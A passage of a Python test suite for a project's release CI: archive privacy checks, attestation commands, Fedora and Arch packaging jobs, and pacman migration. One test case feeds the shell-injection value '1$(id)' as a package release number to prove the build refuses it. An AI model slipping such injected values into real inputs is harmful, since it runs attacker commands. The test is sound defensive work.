    texts = list(_archived_texts(vendored=True))
    if (ROOT / "vendor").is_dir():
        assert texts, "vendor/ exists but nothing of it would be archived"
    assert vendored_home_problems(texts, str(Path.home())) == []


def vendored_home_problems(texts, home):
    home = home.rstrip("/") + "/"
    return [f"{name}: names this machine's home folder" for name, text in texts if home in text]


def tar_content_problems(data, home):
    """The content check over a tar archive, with the vendor/ split of _archived_texts():
    vendor/ members only for this machine's home folder, every other member in full."""
    problems, vendored = [], []
    with tarfile.open(fileobj=io.BytesIO(data)) as archive:
        for member in archive.getmembers():
            if member.isfile():
                try:
                    text = archive.extractfile(member).read().decode("utf-8")
                except UnicodeDecodeError:
                    continue
                if member.name.startswith("vendor/"):
                    vendored.append((member.name, text))
                else:
                    problems += content_problems(member.name, text)
    return problems + vendored_home_problems(vendored, home)


def test_the_archive_of_head_has_no_home_path_or_personal_email():
    data = _git("archive", "--worktree-attributes", "--format=tar", "HEAD")
    assert tar_content_problems(data, str(Path.home())) == []


def _tar(files):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as archive:
        for name, text in files.items():
            raw = text.encode("utf-8")
            info = tarfile.TarInfo(name)
            info.size = len(raw)
            archive.addfile(info, io.BytesIO(raw))
    return buf.getvalue()


def test_proof_the_head_archive_check_splits_vendor():
    # A vendored author's address passes; the same text outside vendor/ fails; a vendor/
    # member naming this machine's home fails; a path merely containing "vendor/" is not vendor/.
    assert tar_content_problems(_tar({"vendor/x/src/lib.rs": "// a.author@example.org\n"}), "/home/builder") == []
    assert tar_content_problems(_tar({"src/x.py": "# a.author@example.org\n"}), "/home/builder") == [
        "src/x.py: email a.author@example.org"]
    assert tar_content_problems(_tar({"vendor/x/build.rs": "// /home/builder/src\n"}), "/home/builder") == [
        "vendor/x/build.rs: names this machine's home folder"]
    assert tar_content_problems(_tar({"docs/vendor/x.md": "a.author@example.org\n"}), "/home/builder") == [
        "docs/vendor/x.md: email a.author@example.org"]


def test_proof_the_upstream_plans_would_fail_the_content_check():
    # The planning files hold the upstream author's home path: only
    # export-ignore keeps them out.
    plans = [name for name in _would_be_committed() if name.startswith("docs/superpowers/")]
    if not plans:
        pytest.skip("no upstream planning files in this checkout")
    found = [problem for name in plans for problem in content_problems(name, (ROOT / name).read_text(encoding="utf-8"))]
    assert any("home folder path" in problem for problem in found)
    assert _export_ignored(plans) == set(plans)
    assert content_problems("x", "see /home/someone/src and me@example.org") == [
        "x: a home folder path", "x: email me@example.org"]


VERIFY_FLAGS = ("--repo flybytech-prog/hearthwire-ai-companion",
                "--signer-workflow flybytech-prog/hearthwire-ai-companion/.github/workflows/release.yml",
                "--source-ref refs/tags/v{version}")


def verify_doc_problems(text, version):
    joined = re.sub(r"\\\n\s*", " ", text)
    commands = re.findall(r"gh attestation verify [^\n`]*", joined)
    if not commands:
        return ["no verify command"]
    return [f"missing {flag.format(version=version)}" for command in commands for flag in VERIFY_FLAGS
            if flag.format(version=version) not in command]


def test_the_verify_command_pins_the_signer_workflow_and_tag():
    version = _pyproject_version()
    for path in (README, PACKAGING / f"RELEASE_NOTES-{version}.md"):
        assert verify_doc_problems(path.read_text(encoding="utf-8"), version) == [], path.name


def test_proof_a_loose_verify_command_is_caught():
    old = "gh attestation verify ./FILE --repo flybytech-prog/hearthwire-ai-companion\n"
    assert verify_doc_problems(old, "1.0.0") == [
        "missing --signer-workflow flybytech-prog/hearthwire-ai-companion/.github/workflows/release.yml",
        "missing --source-ref refs/tags/v1.0.0"]



# --- Fedora: QML dependencies by capability, and no rpmlint filters ---------------------------------

# Optional at runtime: the Chat tab shows an install hint without it.
OPTIONAL_QML = {"QtWebEngine"}


def plasmoid_qml_imports():
    found = set()
    for path in (ROOT / "plasmoid" / "contents").rglob("*.qml"):
        found |= set(re.findall(r"(?m)^\s*import ((?:Qt|org\.kde)[A-Za-z0-9.]*)", path.read_text(encoding="utf-8")))
    return found


def spec_qml_problems(spec, imports):
    problems = []
    requires = set(re.findall(r"(?m)^Requires:\s+qt6qml\(([^)]+)\)$", spec))
    recommends = set(re.findall(r"(?m)^Recommends:\s+qt6qml\(([^)]+)\)$", spec))
    for module in sorted(imports - OPTIONAL_QML - requires):
        problems.append(f"QML module {module} is not required")
    for module in sorted((imports & OPTIONAL_QML) - recommends):
        problems.append(f"optional QML module {module} is not recommended")
    for module in sorted((requires | recommends) - imports):
        problems.append(f"qt6qml({module}) is not imported by the plasmoid")
    # rpmlint's explicit-lib-dependency: never name a lib* package as a dependency.
    for name in re.findall(r"(?m)^(?:Requires|Recommends):\s+(lib\S*)", spec):
        problems.append(f"explicit lib dependency {name}")
    return problems


def test_the_spec_requires_every_imported_qml_module_by_capability():
    imports = plasmoid_qml_imports()
    assert {"QtQuick.Shapes", "org.kde.plasma.plasmoid", "QtWebEngine"} <= imports
    assert spec_qml_problems(SPEC.read_text(encoding="utf-8"), imports) == []


def test_proof_the_dry_run_spec_and_a_missing_module_are_caught():
    imports = plasmoid_qml_imports()
    spec = SPEC.read_text(encoding="utf-8")
    old = spec.replace("Requires:       qt6qml(org.kde.plasma.plasmoid)\n", "Requires:       libplasma\n")
    assert spec_qml_problems(old, imports) == [
        "QML module org.kde.plasma.plasmoid is not required", "explicit lib dependency libplasma"]
    assert spec_qml_problems(spec, imports | {"QtQuick.Particles"}) == ["QML module QtQuick.Particles is not required"]
    no_web = spec.replace("Recommends:     qt6qml(QtWebEngine)\n", "")
    assert spec_qml_problems(no_web, imports) == ["optional QML module QtWebEngine is not recommended"]


# rpmlint findings that may be filtered, each with its reason. None: every
# rpmlint error fails the Fedora build; warnings (such as the missing man page
# for /usr/bin/hearthwire, whose documentation is --help) don't fail it.
ALLOWED_RPMLINT_FILTERS = {}


def rpmlint_problems(workflow, filter_files):
    problems = []
    for command in re.findall(r"rpmlint\b[^\n]*", workflow):
        if re.search(r"\s(-r|--rpmlintrc|-i|--ignore-unused-rpmlintrc|-c|--checks|--config)\b", command):
            problems.append(f"rpmlint runs with a filter or config: {command.strip()}")
    for name, text in filter_files.items():
        entries = [line.strip() for line in text.splitlines() if line.strip() and not line.lstrip().startswith("#")]
        for entry in entries:
            if entry not in ALLOWED_RPMLINT_FILTERS:
                problems.append(f"{name}: filter not allowed: {entry}")
    return problems


def _rpmlint_filter_files():
    return {str(path.relative_to(ROOT)): path.read_text(encoding="utf-8")
            for path in PACKAGING.rglob("*") if path.is_file() and "rpmlint" in path.name}


def test_rpmlint_runs_unfiltered_so_every_error_fails():
    workflow = WORKFLOW.read_text(encoding="utf-8")
    assert len(re.findall(r"(?m)^\s+(?:run: )?rpmlint ", workflow)) == 2  # the spec and the built rpm
    assert rpmlint_problems(workflow, _rpmlint_filter_files()) == []


def test_proof_an_rpmlint_filter_is_caught():
    filters = {"packaging/fedora/hearthwire.rpmlintrc": 'addFilter("explicit-lib-dependency")\n'}
    assert rpmlint_problems("", filters) == [
        'packaging/fedora/hearthwire.rpmlintrc: filter not allowed: addFilter("explicit-lib-dependency")']
    assert rpmlint_problems("        run: rpmlint -r x.rpmlintrc /build/a.rpm\n", {}) == [
        "rpmlint runs with a filter or config: rpmlint -r x.rpmlintrc /build/a.rpm"]


# --- task 017 C: the split Arch packages, the app jobs and the release assets ------------------------

BASH = shutil.which("bash")


def _run_block(step):
    """The shell text of a step's ``run: |`` block, dedented."""
    lines = step.splitlines()
    for number, line in enumerate(lines):
        match = re.fullmatch(r"(\s*)run: \|", line)
        if not match:
            continue
        indent, block = len(match.group(1)), []
        for line in lines[number + 1:]:
            if line.strip() and len(line) - len(line.lstrip()) <= indent:
                break
            block.append(line)
        return textwrap.dedent("\n".join(block)) + "\n"
    raise AssertionError("no run: | block")


def _step(job, name):
    found = [step for step in _steps(_workflow_jobs()[job]) if step.startswith(f"name: {name}\n")]
    assert len(found) == 1, (job, name)
    return found[0]


def _run_script(script, env, replace=()):
    """Run a workflow step's script the way the runner does (bash -eo pipefail)."""
    if BASH is None:
        pytest.skip("no bash")
    assert "${{" not in script  # Only env values, no expressions: the test sets them all.
    for old, new in replace:
        assert old in script
        script = script.replace(old, new)
    return subprocess.run([BASH, "--noprofile", "--norc", "-eo", "pipefail", "-c", script],
                          env={"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "LC_ALL": "C", **env},
                          capture_output=True, text=True, timeout=60, check=False)


def _outputs(path):
    return dict(line.split("=", 1) for line in path.read_text(encoding="utf-8").splitlines()) if path.exists() else {}


def _sha256(data):
    return hashlib.sha256(data).hexdigest()


ARCH_RECORD = "Record the packages and their sha256"
APP_RECORD = "Record the package and its sha256"
HELPER_PKG = "hearthwire-helper-1.2.1-1-any.pkg.tar.zst"
WIDGET_PKG = "hearthwire-1.2.1-1-any.pkg.tar.zst"
APP_PKG = "hearthwire-hyprland-1.2.1-1-x86_64.pkg.tar.zst"


def _record(tmp_path, job, step, files, pkgrel="1"):
    """Run a build job's record step on a staged /build holding FILES {name: bytes or None for a symlink}."""
    build = tmp_path / "build"
    build.mkdir()
    (build / "PKGBUILD").write_text(f"pkgname=x\npkgver=1.2.1\npkgrel={pkgrel}\n", encoding="utf-8")
    for name, data in files.items():
        if data is None:
            (build / name).symlink_to(build / "PKGBUILD")
        else:
            (build / name).write_bytes(data)
    output = tmp_path / "output"
    completed = _run_script(_run_block(_step(job, step)), {"VERSION": "1.2.1", "GITHUB_OUTPUT": str(output)},
                            replace=[("/build", str(build))])
    return completed.returncode, _outputs(output)


def test_the_arch_build_keeps_exactly_its_one_package_by_name(tmp_path):
    status, outputs = _record(tmp_path, "arch-build", ARCH_RECORD, {WIDGET_PKG: b"widget"})
    assert status == 0
    assert outputs == {"file": WIDGET_PKG, "sha256": _sha256(b"widget")}


def test_the_arch_build_name_follows_the_pkgbuilds_pkgrel(tmp_path):
    status, outputs = _record(tmp_path, "arch-build", ARCH_RECORD, {"hearthwire-1.2.1-3-any.pkg.tar.zst": b"w"},
                              pkgrel="3")
    assert status == 0
    assert outputs["file"] == "hearthwire-1.2.1-3-any.pkg.tar.zst"


@pytest.mark.parametrize("files, pkgrel", [
    ({HELPER_PKG: b"h", WIDGET_PKG: b"w"}, "1"),  # the 1.2 shape: a separate helper package
    ({HELPER_PKG: b"h"}, "1"),
    ({}, "1"),
    ({WIDGET_PKG: b"w", "hearthwire-debug-1.2.1-1-any.pkg.tar.zst": b"d"}, "1"),
    ({"hearthwire-1.2.1-2-any.pkg.tar.zst": b"w"}, "1"),  # a stray build
    ({"hearthwire-1.1.0-1-any.pkg.tar.zst": b"w"}, "1"),
    ({"hearthwire-1.2.1-1-x86_64.pkg.tar.zst": b"w"}, "1"),
    ({WIDGET_PKG: None}, "1"),  # a symlink, not a package
    ({WIDGET_PKG: b"w"}, "1$(id)"),
    ({WIDGET_PKG: b"w"}, ""),
])
def test_proof_the_arch_build_refuses_any_other_set_of_files(tmp_path, files, pkgrel):
    status, outputs = _record(tmp_path, "arch-build", ARCH_RECORD, files, pkgrel)
    assert status != 0
    assert outputs == {}


def test_the_app_build_keeps_exactly_its_one_package_by_name(tmp_path):
    status, outputs = _record(tmp_path, "hyprland-build", APP_RECORD, {APP_PKG: b"app"})
    assert status == 0
    assert outputs == {"file": APP_PKG, "sha256": _sha256(b"app")}


@pytest.mark.parametrize("files", [
    {},
    {APP_PKG: b"a", "hearthwire-hyprland-debug-1.2.1-1-x86_64.pkg.tar.zst": b"d"},  # makepkg's debug split
    {"hearthwire-hyprland-1.2.1-1-any.pkg.tar.zst": b"a"},
    {"hearthwire-hyprland-1.2.1-2-x86_64.pkg.tar.zst": b"a"},
    {APP_PKG: None},
])
def test_proof_the_app_build_refuses_any_other_set_of_files(tmp_path, files):
    status, outputs = _record(tmp_path, "hyprland-build", APP_RECORD, files)
    assert status != 0
    assert outputs == {}


def arch_job_problems(jobs):
    """arch-build names its one package exactly; arch-test installs it alone (plan 027 section 1)."""
    problems = []
    build = jobs["arch-build"]
    if 'widget="hearthwire-$VERSION-$release-any.pkg.tar.zst"' not in build:
        problems.append("arch-build does not name widget exactly")
    if '[ "$#" -eq 1 ] || exit 1' not in build:
        problems.append("arch-build does not insist on exactly one package")
    if re.search(r'hearthwire-"\$VERSION"-\*', build):
        problems.append("arch-build takes packages by a glob")
    uploads = [step for step in _steps(build) if "uses: actions/upload-artifact@" in step]
    if len(uploads) != 1 or "          name: package-arch\n" not in uploads[0] \
            or "/build/${{ steps.package.outputs.file }}" not in uploads[0]:
        problems.append("arch-build does not keep exactly package-arch")
    test = jobs["arch-test"]
    if re.findall(r"(?m)^\s*pacman -U [^\n]*$", test) != ['          pacman -U --noconfirm "/tmp/package/$PACKAGE_FILE"']:
        problems.append("arch-test does not install the one package alone")
    if 'namcap "/tmp/package/$PACKAGE_FILE" | tee /tmp/namcap.txt' not in test:
        problems.append("arch-test does not lint the package")
    if len(re.findall(r'check-install\.sh" "\$VERSION"', test)) != 2 or "libsecret" not in test:
        problems.append("arch-test does not check the install with and without the optional packages")
    # The 1.2 helper package is gone from every job (only the migration test names its published file).
    for job, body in jobs.items():
        if job != "migration-test" and re.search(r"HELPER_|helper-file|helper-sha256|package-arch-helper|"
                                                 r"hearthwire-helper-", body):
            problems.append(f"{job} names the hearthwire-helper package")
    return problems


def test_the_arch_jobs_handle_the_one_package():
    assert arch_job_problems(_workflow_jobs()) == []


def test_proof_the_old_split_arch_packages_are_caught():
    jobs = _workflow_jobs()
    two = jobs["arch-build"].replace('[ "$#" -eq 1 ] || exit 1', '[ "$#" -eq 2 ] || exit 1').replace(
        'widget="hearthwire-$VERSION-$release-any.pkg.tar.zst"',
        'helper="hearthwire-helper-$VERSION-$release-any.pkg.tar.zst"\n          widget=x')
    assert arch_job_problems(dict(jobs, **{"arch-build": two})) == [
        "arch-build does not name widget exactly", "arch-build does not insist on exactly one package",
        "arch-build names the hearthwire-helper package"]
    glob = jobs["arch-build"] + '\n          set -- /build/hearthwire-"$VERSION"-*-any.pkg.tar.zst\n'
    assert arch_job_problems(dict(jobs, **{"arch-build": glob})) == ["arch-build takes packages by a glob"]
    both = jobs["arch-test"].replace('pacman -U --noconfirm "/tmp/package/$PACKAGE_FILE"',
                                     'pacman -U --noconfirm "/tmp/helper/$HELPER_FILE" "/tmp/package/$PACKAGE_FILE"')
    assert both != jobs["arch-test"]
    assert arch_job_problems(dict(jobs, **{"arch-test": both})) == [
        "arch-test does not install the one package alone", "arch-test names the hearthwire-helper package"]
    second = jobs["arch-build"].replace("    steps:\n", "    steps:\n      - name: Keep the helper package\n"
                                        "        uses: actions/upload-artifact@x\n        with:\n"
                                        "          name: package-arch-helper\n", 1)
    assert "arch-build does not keep exactly package-arch" in arch_job_problems(dict(jobs, **{"arch-build": second}))
    unlinted = jobs["arch-test"].replace('namcap "/tmp/package/$PACKAGE_FILE"', "namcap /dev/null")
    assert arch_job_problems(dict(jobs, **{"arch-test": unlinted})) == ["arch-test does not lint the package"]


def build_test_permission_problems(jobs):
    """Build and install-test jobs run third-party packages: no token permission at all."""
    problems = []
    for job, body in jobs.items():
        if not re.search(r"-(build|test)$", job):
            continue
        if not re.search(r"(?m)^    permissions: \{\}$", body) or re.search(r"(?m)^      [a-z-]+: (read|write)$", body):
            problems.append(f"{job}: permissions are not {{}}")
    return problems


def test_every_build_and_test_job_has_no_permissions():
    jobs = _workflow_jobs()
    assert len([job for job in jobs if re.search(r"-(build|test)$", job)]) == 11
    assert build_test_permission_problems(jobs) == []


def test_proof_a_build_or_test_job_with_a_permission_is_caught():
    jobs = _workflow_jobs()
    for job in ("hyprland-build", "hyprland-test", "hyprland-widget-test", "arch-build", "migration-test"):
        mutated = jobs[job].replace("    permissions: {}\n", "    permissions:\n      contents: read\n", 1)
        assert build_test_permission_problems(dict(jobs, **{job: mutated})) == [f"{job}: permissions are not {{}}"]


def app_job_problems(jobs):
    """hyprland-build, hyprland-test and hyprland-widget-test: own pinned containers, makepkg as builder, the app checks.

    Plan 025: hyprland-test installs the one app file alone (no helper package,
    the helper is inside). Plan 027: hyprland-widget-test proves the app
    carries the widget: pacman refuses the widget package next to it, and the
    app alone with Plasma passes the widget's whole install check.
    """
    problems = []
    build, test, widget = jobs["hyprland-build"], jobs["hyprland-test"], jobs["hyprland-widget-test"]
    for job, tag in (("hyprland-build", "archlinux:base-devel"), ("hyprland-test", "archlinux:latest"),
                     ("hyprland-widget-test", "archlinux:latest")):
        if _image_tag(jobs[job]) != tag:
            problems.append(f"{job} does not run in a pinned {tag}")
    if "    needs: [source, tests]" not in build:
        problems.append("hyprland-build does not wait for the tests")
    if ('install -m 0644 -o builder "/tmp/source/hearthwire-$VERSION/packaging/arch-hyprland/PKGBUILD" '
            "/build/PKGBUILD") not in build:
        problems.append("hyprland-build does not build packaging/arch-hyprland/PKGBUILD")
    script = "\n".join(_run_block(step) for step in _steps(build) if "run: |" in step)
    makepkg = [line for line in re.findall(r"[^\n]*\bmakepkg\b[^\n]*", script) if not line.lstrip().startswith("#")]
    if len(makepkg) != 1 or not re.fullmatch(r"su builder -c 'cd /build && PACKAGER=\"[^\"]+\" makepkg --nodeps "
                                             r"--noconfirm'", makepkg[0].strip()):
        problems.append("hyprland-build does not run makepkg as builder")
    # The helper's build tools too (plan 025): the PKGBUILD builds its wheel.
    tools = re.sub(r"\\\n\s*", " ", next((step for step in _steps(build) if "pacman -Syu" in step), ""))
    for tool in ("python-build", "python-installer", "python-setuptools", "python-wheel", "hicolor-icon-theme"):
        if not re.search(rf"\s{re.escape(tool)}(\s|$)", tools):
            problems.append(f"hyprland-build does not install {tool}")
    if "namcap /build/PKGBUILD | tee /tmp/namcap.txt" not in build:
        problems.append("hyprland-build does not lint the PKGBUILD")
    if 'app="hearthwire-hyprland-$VERSION-$release-x86_64.pkg.tar.zst"' not in build \
            or '[ "$#" -eq 1 ] || exit 1' not in build:
        problems.append("hyprland-build does not name its one package exactly")
    if "    needs: [source, hyprland-build]" not in test:
        problems.append("hyprland-test does not wait for the app build only")
    downloads = sorted(re.search(r"(?m)^          name: (\S+)$", step).group(1) for step in _downloads(test))
    if downloads != ["package-hyprland", "source"]:
        problems.append(f"hyprland-test takes {downloads}, expected the source and the app")
    installs = re.findall(r"(?m)^\s*pacman -U [^\n]*$", test)
    if installs != ['          pacman -U --noconfirm "/tmp/app/$APP_FILE"']:
        problems.append("hyprland-test does not install the app package alone")
    if not re.search(r"(?m)^\s*pacman -S --noconfirm --needed binutils$", test):
        problems.append("hyprland-test has no readelf (binutils)")
    for check in ('check-install.sh" --helper-only --package hearthwire-hyprland "$VERSION"',
                  'check-install-app.sh" "$VERSION"'):
        if test.count(check) != 2:
            problems.append(f"hyprland-test does not run {check.split('.sh')[0]}.sh with and without the options")
    if 'namcap "/tmp/app/$APP_FILE" | tee /tmp/namcap.txt' not in test:
        problems.append("hyprland-test does not lint the app package")
    if "    needs: [source, arch-build, hyprland-build]" not in widget:
        problems.append("hyprland-widget-test does not wait for both builds")
    downloads = sorted(re.search(r"(?m)^          name: (\S+)$", step).group(1) for step in _downloads(widget))
    if downloads != ["package-arch", "package-hyprland", "source"]:
        problems.append(f"hyprland-widget-test takes {downloads}, expected the source, the widget and the app")
    installs = [line.strip() for line in re.findall(r"(?m)^\s*(?:if refused=\$\()?pacman -U [^\n]*$", widget)]
    if installs != [f"{PAIR_REFUSED}", 'pacman -U --noconfirm "/tmp/app/$APP_FILE"']:
        problems.append("hyprland-widget-test does not refuse the widget next to the app, then install the app alone")
    problems += _pair_refusal_problems(widget)
    plasma = " ".join(re.findall(r"(?m)^\s*pacman -S --noconfirm --needed --asdeps ([^\n]*)$",
                                 re.sub(r"\\\n\s*", " ", widget))).split()
    if not set(WIDGET_DEPENDS) <= set(plasma):
        problems.append(f"hyprland-widget-test does not install the widget's Plasma depends "
                        f"{sorted(set(WIDGET_DEPENDS) - set(plasma))}")
    if 'check-install.sh" --package hearthwire-hyprland "$VERSION"' not in widget \
            or "--helper-only" in widget:
        problems.append("hyprland-widget-test does not check the whole widget from the app package")
    remove = next((step for step in _steps(widget) if "pacman -R" in step), "")
    if not re.search(r"(?m)^\s*pacman -R --noconfirm hearthwire-hyprland$", remove) \
            or "/usr/share/plasma/plasmoids/io.github.flybytechprog.hearthwire" not in remove:
        problems.append("hyprland-widget-test does not check that removing the app removes the widget")
    for job, body in (("hyprland-test", test), ("hyprland-widget-test", widget)):
        if re.search(r"HELPER_FILE|package-arch-helper|hearthwire-helper-", body):
            problems.append(f"{job} takes the hearthwire-helper package")
    return problems


# Task 027 (diagnose-coinstall): a refusal is pacman's exact one, not any failure. If one of the
# two provided the other's name, pacman would drop that one from the targets with a warning and
# install the other (exit 0); a failure for another reason (a missing depends) must not pass either.
PAIR_REFUSED = 'if refused=$(pacman -U --noconfirm "/tmp/package/$PACKAGE_FILE" "/tmp/app/$APP_FILE" 2>&1); then'
PAIR_REFUSAL_LINES = ("error: unresolvable package conflicts detected",
                      ":: hearthwire-$VERSION-1 and hearthwire-hyprland-$VERSION-1 are in conflict")


def _pair_refusal_problems(widget):
    step = next((step for step in _steps(widget) if PAIR_REFUSED in step), "")
    lines = [line.strip() for line in step.splitlines()]
    problem = ["hyprland-widget-test does not check pacman's exact refusal of the pair"]
    if PAIR_REFUSED not in lines or not re.search(r"(?m)^\s*exit 1$", step.split(PAIR_REFUSED, 1)[1].split("fi\n", 1)[0]):
        return problem
    after = lines[lines.index(PAIR_REFUSED):]
    for expected in PAIR_REFUSAL_LINES:
        match = f'*"{expected}"*) ;;'
        if match not in after or not re.fullmatch(r"\*\) .*exit 1 ;;", after[after.index(match) + 1]):
            return problem
    for name in ("hearthwire", "hearthwire-hyprland"):
        if name not in step.split("for name in ", 1)[-1].split(";", 1)[0].split():
            return ["hyprland-widget-test does not prove neither package is installed after the refusal"]
    return []


def test_the_app_is_built_and_install_tested_in_its_own_pinned_containers():
    jobs = _workflow_jobs()
    assert app_job_problems(jobs) == []
    # The same pinned images as the Arch jobs (README "For maintainers" refreshes them together).
    for app, arch in (("hyprland-build", "arch-build"), ("hyprland-test", "arch-test"),
                      ("hyprland-widget-test", "arch-test")):
        assert re.search(r"(?m)^    container: .*$", jobs[app]).group(0) == re.search(
            r"(?m)^    container: .*$", jobs[arch]).group(0)


APP_MUTATIONS_C = [
    ("hyprland-build", "# archlinux:base-devel", "# archlinux:latest",
     "hyprland-build does not run in a pinned archlinux:base-devel"),
    ("hyprland-test", re.compile(r"archlinux@sha256:[0-9a-f]{64} # archlinux:latest"), "archlinux:latest",
     "hyprland-test does not run in a pinned archlinux:latest"),
    ("hyprland-widget-test", re.compile(r"archlinux@sha256:[0-9a-f]{64} # archlinux:latest"), "archlinux:latest",
     "hyprland-widget-test does not run in a pinned archlinux:latest"),
    ("hyprland-build", "su builder -c 'cd /build && PACKAGER=", "sh -c 'cd /build && PACKAGER=",
     "hyprland-build does not run makepkg as builder"),
    ("hyprland-build", "packaging/arch-hyprland/PKGBUILD", "packaging/arch/PKGBUILD",
     "hyprland-build does not build packaging/arch-hyprland/PKGBUILD"),
    ("hyprland-build", '[ "$#" -eq 1 ] || exit 1', '[ "$#" -ge 1 ] || exit 1',
     "hyprland-build does not name its one package exactly"),
    ("hyprland-build", " python-installer ", " ", "hyprland-build does not install python-installer"),
    ("hyprland-test", "    needs: [source, hyprland-build]", "    needs: [source, arch-build, hyprland-build]",
     "hyprland-test does not wait for the app build only"),
    ("hyprland-test", "name: package-hyprland\n", "name: package-arch-helper\n",
     "hyprland-test takes ['package-arch-helper', 'source'], expected the source and the app"),
    ("hyprland-test", 'pacman -U --noconfirm "/tmp/app/$APP_FILE"',
     'pacman -U --noconfirm "/tmp/helper/$HELPER_FILE" "/tmp/app/$APP_FILE"',
     "hyprland-test does not install the app package alone"),
    ("hyprland-test", 'pacman -U --noconfirm "/tmp/app/$APP_FILE"',
     'pacman -U --noconfirm "/tmp/helper/$HELPER_FILE" "/tmp/app/$APP_FILE"',
     "hyprland-test takes the hearthwire-helper package"),
    ("hyprland-test", "pacman -S --noconfirm --needed binutils\n", "true\n", "hyprland-test has no readelf (binutils)"),
    ("hyprland-test", 'check-install-app.sh" "$VERSION"', 'check-install.sh" "$VERSION"',
     'hyprland-test does not run check-install-app.sh with and without the options'),
    ("hyprland-test", " --package hearthwire-hyprland ", " ",
     "hyprland-test does not run check-install.sh with and without the options"),
    ("hyprland-widget-test", PAIR_REFUSED, 'if false; then',
     "hyprland-widget-test does not refuse the widget next to the app, then install the app alone"),
    # Task 027 (diagnose-coinstall): pacman's exact refusal, never any failure.
    ("hyprland-widget-test", PAIR_REFUSAL_LINES[0], "error:",
     "hyprland-widget-test does not check pacman's exact refusal of the pair"),
    ("hyprland-widget-test", PAIR_REFUSAL_LINES[1], "are in conflict",
     "hyprland-widget-test does not check pacman's exact refusal of the pair"),
    ("hyprland-widget-test", '*) echo "::error::pacman refused the pair for another reason"; exit 1 ;;', "*) ;;",
     "hyprland-widget-test does not check pacman's exact refusal of the pair"),
    ("hyprland-widget-test", '  echo "::error::pacman installed a package from a transaction with both"\n            exit 1\n',
     '  echo "::error::pacman installed a package from a transaction with both"\n',
     "hyprland-widget-test does not check pacman's exact refusal of the pair"),
    ("hyprland-widget-test", "for name in hearthwire hearthwire-hyprland; do", "for name in hearthwire; do",
     "hyprland-widget-test does not prove neither package is installed after the refusal"),
    ("hyprland-widget-test", 'pacman -U --noconfirm "/tmp/app/$APP_FILE"\n',
     'pacman -U --noconfirm "/tmp/package/$PACKAGE_FILE" "/tmp/app/$APP_FILE"\n',
     "hyprland-widget-test does not refuse the widget next to the app, then install the app alone"),
    ("hyprland-widget-test", "name: package-arch\n", "name: package-arch-helper\n",
     "hyprland-widget-test takes ['package-arch-helper', 'package-hyprland', 'source'], expected the source, "
     "the widget and the app"),
    ("hyprland-widget-test", " kirigami ", " ",
     "hyprland-widget-test does not install the widget's Plasma depends ['kirigami']"),
    ("hyprland-widget-test", " --package hearthwire-hyprland ", " --helper-only --package hearthwire-hyprland ",
     "hyprland-widget-test does not check the whole widget from the app package"),
    ("hyprland-widget-test", "/usr/share/plasma/plasmoids/io.github.flybytechprog.hearthwire", "/usr/share/x",
     "hyprland-widget-test does not check that removing the app removes the widget"),
]


@pytest.mark.parametrize("job, old, new, problem", APP_MUTATIONS_C)
def test_proof_an_app_job_off_the_plan_is_caught(job, old, new, problem):
    jobs = _workflow_jobs()
    if isinstance(old, re.Pattern):
        mutated = old.sub(new, jobs[job])
    else:
        mutated = jobs[job].replace(old, new)
    assert mutated != jobs[job]
    assert problem in app_job_problems(dict(jobs, **{job: mutated}))


# Task 027: the published v1.2.2 Arch files, sha256 from that release's SHA256SUMS (hand-copied, never
# downloaded by the tests), and where the migration test takes them from.
PUBLISHED_122 = {
    "hearthwire-helper-1.2.2-1-any.pkg.tar.zst": "c7b9dd3286e9e55131da789a71cf1b32bf5b1abfbb42aff7dc2a37239279caea",
    "hearthwire-1.2.2-1-any.pkg.tar.zst": "5ecae6c4e70ea5906e0aacce77f68c91e41c0826572e00b7f668ba97bedaa87c",
    "hearthwire-hyprland-1.2.2-1-x86_64.pkg.tar.zst": "3e088c8e7dcfcf1306c09aaca875c5d2ba0f5b588d07571b20c98c162673d74b",
}
PUBLISHED_URL = "https://github.com/flybytech-prog/hearthwire-ai-companion/releases/download/v1.2.2/"
OLD = {"helper": "/tmp/old/hearthwire-helper-1.2.2-1-any.pkg.tar.zst",
       "widget": "/tmp/old/hearthwire-1.2.2-1-any.pkg.tar.zst",
       "app": "/tmp/old/hearthwire-hyprland-1.2.2-1-x86_64.pkg.tar.zst"}
# pacman's hidden --ask=4 (ALPM_QUESTION_CONFLICT_PKG) answers "Remove X? [y/N]" with y.
ASK = "pacman -U --noconfirm --ask=4 "
OLD_PACKAGES = {"helper": "hearthwire-helper", "widget": "hearthwire", "app": "hearthwire-hyprland"}
# Review L1 / audit I2: pacman's exact question (format "%s-%s and %s-%s are in conflict. Remove
# %s?", the new package first), as the README quotes it with the version filled in.
CONFLICT_LINES = {
    ("helper", "widget"): ":: hearthwire-$VERSION-1 and hearthwire-helper-1.2.2-1 are in conflict. "
                          "Remove hearthwire-helper? [y/N]",
    ("widget", "app"): ":: hearthwire-hyprland-$VERSION-1 and hearthwire-1.2.2-1 are in conflict. "
                       "Remove hearthwire? [y/N]",
}


def _migration_scenario(steps, old, new, question):
    """The step that installs OLD (published files, one transaction) and moves to NEW, or None."""
    install_old = f"pacman -U --noconfirm {' '.join(OLD[name] for name in old)}"
    found = [step for step in steps if re.search(rf"(?m)^\s*{re.escape(install_old)}$", step)]
    if len(found) != 1:
        return f"installs {'+'.join(old)} 1.2.2 in one transaction {len(found)} times"
    step = found[0]
    lines = [line.strip() for line in step.splitlines()]
    plain = f'pacman -U --noconfirm "{new}"'
    if question:
        # Refused without the answer (pacman asked exactly this question and its default No changed
        # nothing), then installed with --ask=4, in that order.
        refused = f'if refused=$({plain} 2>&1); then'
        if refused not in lines or f'{ASK}"{new}"' not in lines:
            return f"does not pin the --ask=4 answer for {'+'.join(old)} -> {new}"
        start, end = lines.index(refused), lines.index(f'{ASK}"{new}"')
        if start > end:
            return f"answers before it proves the question for {'+'.join(old)}"
        if not re.search(r"(?m)^\s*exit 1$", step.split(refused, 1)[1].split("fi\n", 1)[0]):
            return f"lets an unasked install of {new} pass"
        between = lines[start:end]
        match = f'*"{CONFLICT_LINES[old]}"*) ;;'
        if match not in between or not re.fullmatch(r"\*\) .*exit 1 ;;", between[between.index(match) + 1]):
            return f"does not check pacman's exact question for {'+'.join(old)} -> {new}"
        for name in old:
            kept = f'[ "$(pacman -Q {OLD_PACKAGES[name]})" = "{OLD_PACKAGES[name]} 1.2.2-1" ] || exit 1'
            if kept not in between:
                return f"does not prove {OLD_PACKAGES[name]} 1.2.2-1 stays after the refusal"
